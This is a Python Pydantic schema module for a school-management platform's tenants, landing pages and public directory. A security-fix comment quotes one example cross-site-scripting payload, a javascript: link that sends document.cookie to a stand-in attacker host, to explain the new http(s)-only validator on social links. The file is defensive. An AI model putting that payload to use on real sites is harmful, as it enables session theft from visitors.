import re
from typing import Optional, Dict, Any, List
from pydantic import BaseModel, ConfigDict, Field, field_validator
from uuid import UUID
from datetime import datetime
from app.core.education_catalog import VALID_INSTITUTION_TYPES, validate_institution_type

# Le slug devient le segment d'URL /:tenantSlug qui identifie
# l'établissement dans toute l'app (login, pages publiques, annuaire —
# voir src/App.tsx). Jusqu'ici aucune validation de format n'existait ni
# côté frontend (CreateTenant.tsx laissait le champ libre en édition
# manuelle) ni ici : un slug contenant une URL complète collée par erreur
# passait tel quel, rendant l'établissement définitivement inaccessible
# via /:slug une fois créé (incident réel — signalé par un utilisateur,
# capture d'écran montrant /https.www.udm.com). DNS-label-like : minuscules,
# chiffres, tirets, ni tiret ni chiffre en tête/fin de segment consécutif.
SLUG_PATTERN = re.compile(r"^[a-z0-9]+(-[a-z0-9]+)*$")


def validate_tenant_slug(v: str) -> str:
    slug = v.strip().lower()
    if not slug:
        raise ValueError("Le slug ne peut pas être vide.")
    if len(slug) > 63:
        raise ValueError("Le slug ne peut pas dépasser 63 caractères.")
    if not SLUG_PATTERN.match(slug):
        raise ValueError(
            "Le slug ne peut contenir que des lettres minuscules, chiffres et tirets "
            "(ex. \"universite-la-source\") — pas d'URL, d'espace ni de caractère spécial."
        )
    return slug


class TenantBase(BaseModel):
    # NE PAS ajouter le validateur de format ici : TenantResponse hérite
    # aussi de TenantBase (voir plus bas), et FastAPI applique les
    # validateurs Pydantic à la SÉRIALISATION de sortie autant qu'à
    # l'entrée. Un tenant existant portant un slug déjà non conforme
    # (créé avant ce correctif, ou legacy) ferait alors planter n'importe
    # quel endpoint qui le renvoie avec un ResponseValidationError/500 —
    # reproduit en local en testant ce correctif avant de l'expédier.
    # Le validateur va uniquement sur les schémas d'ÉCRITURE
    # (TenantCreate, TenantWithAdminCreate) plus bas.
    name: str
    slug: str
    type: str
    email: Optional[str] = None
    phone: Optional[str] = None
    address: Optional[str] = None
    website: Optional[str] = None


# Institutional-readiness audit (2026-09): TenantCreate.type accepted any
# string — POST /tenants/ (create_tenant, tenants.py) never validated it
# at all, unlike /auth/register-school/ (auth.py) which restricts to this
# exact set. Both CreateTenant.tsx and CreateTenantWithAdmin.tsx (the only
# two UIs that hit this endpoint) already only ever send one of these five
# values, so this closes the gap without touching any real usage.
VALID_TENANT_TYPES = VALID_INSTITUTION_TYPES


class TenantCreate(TenantBase):
    country: Optional[str] = "GN"
    currency: Optional[str] = "GNF"
    academic_year_start: Optional[datetime] = None
    academic_year_end: Optional[datetime] = None
    levels: Optional[List[str]] = None
    terms: Optional[List[Dict[str, Any]]] = None

    @field_validator("slug")
    @classmethod
    def _validate_slug(cls, v: str) -> str:
        return validate_tenant_slug(v)

    @field_validator("type")
    @classmethod
    def _validate_type(cls, v: str) -> str:
        return validate_institution_type(v)


class TenantUpdate(BaseModel):
    name: Optional[str] = None
    email: Optional[str] = None
    phone: Optional[str] = None
    address: Optional[str] = None
    website: Optional[str] = None
    is_active: Optional[bool] = None
    settings: Optional[Dict[str, Any]] = None


class TenantResponse(TenantBase):
    id: UUID
    currency: Optional[str] = None
    timezone: Optional[str] = None
    city: Optional[str] = None
    country: Optional[str] = None
    region: Optional[str] = None
    prefecture: Optional[str] = None
    commune: Optional[str] = None
    created_at: datetime
    updated_at: datetime
    is_active: bool
    settings: Optional[Dict[str, Any]] = Field(default_factory=dict)
    # Extra fields for super admin views
    student_count: Optional[int] = None
    user_count: Optional[int] = None

    model_config = ConfigDict(from_attributes=True)


class TenantWithAdminCreate(BaseModel):
    """Schema for creating a tenant along with its first admin user (SUPER_ADMIN only)."""
    # Tenant fields
    name: str
    slug: str
    type: str
    email: Optional[str] = None
    phone: Optional[str] = None
    address: Optional[str] = None
    website: Optional[str] = None
    country: Optional[str] = "GN"
    currency: Optional[str] = "GNF"
    levels: Optional[List[str]] = None
    # Admin user fields — no password field by design: SUPER_ADMIN never
    # sets or sees the establishment admin's credential, only triggers an
    # emailed activation link (see create_tenant_with_admin()).
    admin_email: str
    admin_first_name: str
    admin_last_name: str

    @field_validator("slug")
    @classmethod
    def _validate_slug(cls, v: str) -> str:
        return validate_tenant_slug(v)

    @field_validator("type")
    @classmethod
    def _validate_type(cls, v: str) -> str:
        return validate_institution_type(v)


class TenantAdminUserCreate(BaseModel):
    """Schema for creating an admin user for an existing tenant (SUPER_ADMIN only).

    No password field by design — see create_tenant_admin_user()."""
    email: str
    first_name: str
    last_name: str
    role: str = "TENANT_ADMIN"


class TenantLandingAnnouncement(BaseModel):
    """A single announcement shown on the tenant landing page."""
    title: str
    body: str
    date: Optional[str] = None
    is_pinned: bool = False
    category: Optional[str] = None


class TenantLandingSettings(BaseModel):
    """Structured landing page settings stored inside Tenant.settings['landing'].

    Every field the frontend's own TenantLandingSettings (src/types/tenant.ts)
    can write MUST be declared here too: PATCH /tenants/settings/ already
    accepts arbitrary landing keys unvalidated, but the PUBLIC read path
    (_build_public_response below) rebuilds TenantLandingSettings(**landing_raw)
    — any key absent from this model is silently dropped there, so omitting
    it here means the admin's choice never reaches the public site at all,
    with no error anywhere to reveal it. Audit 2026-08-28 (templates de site
    public) found 11 fields missing this way — tagline, facebook, instagram,
    twitter, youtube, opening_hours, features, show_gallery, school_motto,
    founded_year, accreditation — despite being genuinely read by all 6 site
    templates (4 legacy + 2 Website Builder premium). Added below.
    """
    logo_url: Optional[str] = None
    banner_url: Optional[str] = None
    description: Optional[str] = None
    tagline: Optional[str] = None
    primary_color: str = "#1e3a5f"
    secondary_color: Optional[str] = None
    custom_domain: Optional[str] = None
    show_stats: bool = True
    show_programs: bool = True
    show_gallery: Optional[bool] = None
    gallery: List[str] = Field(default_factory=list)
    announcements: List[TenantLandingAnnouncement] = Field(default_factory=list)
    contact_email: Optional[str] = None
    contact_phone: Optional[str] = None
    opening_hours: Optional[str] = None
    # Réseaux sociaux — deux conventions de nommage coexistent côté
    # templates (facebook/instagram/twitter/youtube sans suffixe, utilisées
    # par les 4 templates legacy et PublicPageView.tsx ; facebook_url/
    # twitter_url/linkedin_url avec suffixe, préférées en premier par les
    # 2 templates premium avec repli sur la forme sans suffixe). Les deux
    # doivent survivre la lecture publique.
    facebook: Optional[str] = None
    instagram: Optional[str] = None
    twitter: Optional[str] = None
    youtube: Optional[str] = None
    facebook_url: Optional[str] = None
    twitter_url: Optional[str] = None
    linkedin_url: Optional[str] = None

    # SECURITY FIX (institutional-readiness audit, 2026-09, 9th sweep):
    # these 7 fields had no protocol validation at all — a tenant admin
    # could set e.g. linkedin_url to "javascript:fetch('https://evil.com/?
    # c='+document.cookie)", which the public, unauthenticated landing-page
    # templates (PublicPageView.tsx, PremiumFooter.tsx, and all 3 legacy
    # HighSchool/University/DefaultLanding templates) rendered straight
    # into an <a href=...} with no sanitization — a javascript: URI still
    # executes on click even with target="_blank" rel="noopener
    # noreferrer" (that combo only blocks window.opener access, not the
    # URI scheme itself). Fixed on both ends, defense-in-depth: the
    # frontend now routes every one of these hrefs through the existing
    # sanitizeUrl() helper (src/lib/sanitize.ts, already used correctly
    # elsewhere in this codebase but missed on these 5 files), and this
    # validator rejects anything but http(s):// at the source.
    @field_validator("facebook", "instagram", "twitter", "youtube",
                      "facebook_url", "twitter_url", "linkedin_url")
    @classmethod
    def _validate_social_link_protocol(cls, v: Optional[str]) -> Optional[str]:
        if v and not v.strip().lower().startswith(("http://", "https://")):
            raise ValueError("Le lien doit commencer par http:// ou https://")
        return v
    features: List[str] = Field(default_factory=list)
    school_motto: Optional[str] = None
    founded_year: Optional[int] = None
    accreditation: Optional[str] = None
    # Website Builder premium (Horizon "public-site") — id of the chosen
    # SiteTemplateDefinition (see src/public-site/registry/siteTemplateRegistry.ts),
    # e.g. "school-excellence". None = tenant hasn't opted in, frontend falls
    # back to the legacy per-group template.
    site_template_id: Optional[str] = None
    # Annuaires (2026-11-25, Q-AN1) : adresses et téléphones des campus publiés seulement si
    # l'établissement l'active (désactivé par défaut).
    show_campuses: bool = False


class TenantPublicCard(BaseModel):
    """Lightweight tenant representation used in public directory listings."""
    id: UUID
    name: str
    slug: str
    type: str
    address: Optional[str] = None
    email: Optional[str] = None
    website: Optional[str] = None
    logo_url: Optional[str] = None
    description: Optional[str] = None
    primary_color: str = "#1e3a5f"
    # Annuaires (2026-11-25) : localisation administrative publique de l'établissement.
    city: Optional[str] = None
    region: Optional[str] = None
    prefecture: Optional[str] = None
    # Date d'inscription de l'établissement : tri « Plus récents » de
    # l'annuaire public (PublicDirectory), sans effet jusqu'ici faute de champ.
    created_at: Optional[datetime] = None

    model_config = ConfigDict(from_attributes=True)


class TenantPublicFacet(BaseModel):
    value: str
    count: int


class TenantPublicFacets(BaseModel):
    """Valeurs présentes dans l'annuaire public (listes de filtres), établissements actifs seulement."""
    types: List[TenantPublicFacet] = Field(default_factory=list)
    regions: List[TenantPublicFacet] = Field(default_factory=list)
    prefectures: List[TenantPublicFacet] = Field(default_factory=list)
    cities: List[TenantPublicFacet] = Field(default_factory=list)


class TenantPublicStats(BaseModel):
    """Aggregate statistics shown on a tenant landing page."""
    student_count: int = 0
    teacher_count: int = 0


class TenantPublicResponse(BaseModel):
    """Full public data for a tenant landing page."""
    id: UUID
    name: str
    slug: str
    type: str
    email: Optional[str] = None
    phone: Optional[str] = None
    address: Optional[str] = None
    website: Optional[str] = None
    is_active: bool
    landing: TenantLandingSettings
    stats: TenantPublicStats
    programs: List[Any] = Field(default_factory=list)
    departments: List[Any] = Field(default_factory=list)
    announcements: List[TenantLandingAnnouncement] = Field(default_factory=list)
    # Annuaires (2026-11-25) — ajouts, aucun champ existant modifié :
    # cycles et leurs niveaux, filières, facultés et leurs départements, campus (si publiés).
    cycles: List[Any] = Field(default_factory=list)
    programs_detail: List[Any] = Field(default_factory=list)
    faculties: List[Any] = Field(default_factory=list)
    campuses: List[Any] = Field(default_factory=list)

    model_config = ConfigDict(from_attributes=True)
